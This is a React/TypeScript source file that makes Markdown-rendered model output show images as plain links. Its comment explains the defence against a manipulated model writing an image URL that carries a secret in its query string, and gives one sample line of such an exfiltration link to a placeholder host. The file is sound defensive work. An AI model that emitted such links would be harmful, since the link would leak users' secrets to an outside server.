import { createContext, useContext, type ReactNode } from 'react'
import type { Components } from 'react-markdown'

const InLink = createContext(false)

/** An image as a link, or as plain text inside a link: an `<a>` cannot hold another one. */
function ImageLink({ src, alt }: { src?: unknown; alt?: ReactNode }) {
  const inLink = useContext(InLink)
  if (typeof src !== 'string' || !src) return <>{alt}</>
  if (inLink) return <>{alt || src}</>
  return (
    <a href={src} target="_blank" rel="noopener noreferrer">
      {alt || src}
    </a>
  )
}

/**
 * Element overrides for every Markdown block that renders model output.
 *
 * Images become links. A model can be talked into writing `![](https://host/?q=<secret>)`, and an
 * `<img>` would send that request the moment it renders. The hub's CSP blocks it too, but apps
 * that reuse these components may not have that CSP. Attached images do not pass through here:
 * MessageBubble lifts `data:` images out of the text first.
 */
export const markdownComponents: Components = {
  a: ({ node: _node, children, ...props }) => (
    <a {...props} target="_blank" rel="noopener noreferrer">
      <InLink.Provider value={true}>{children}</InLink.Provider>
    </a>
  ),
  img: ({ src, alt }) => <ImageLink src={src} alt={alt} />,
}
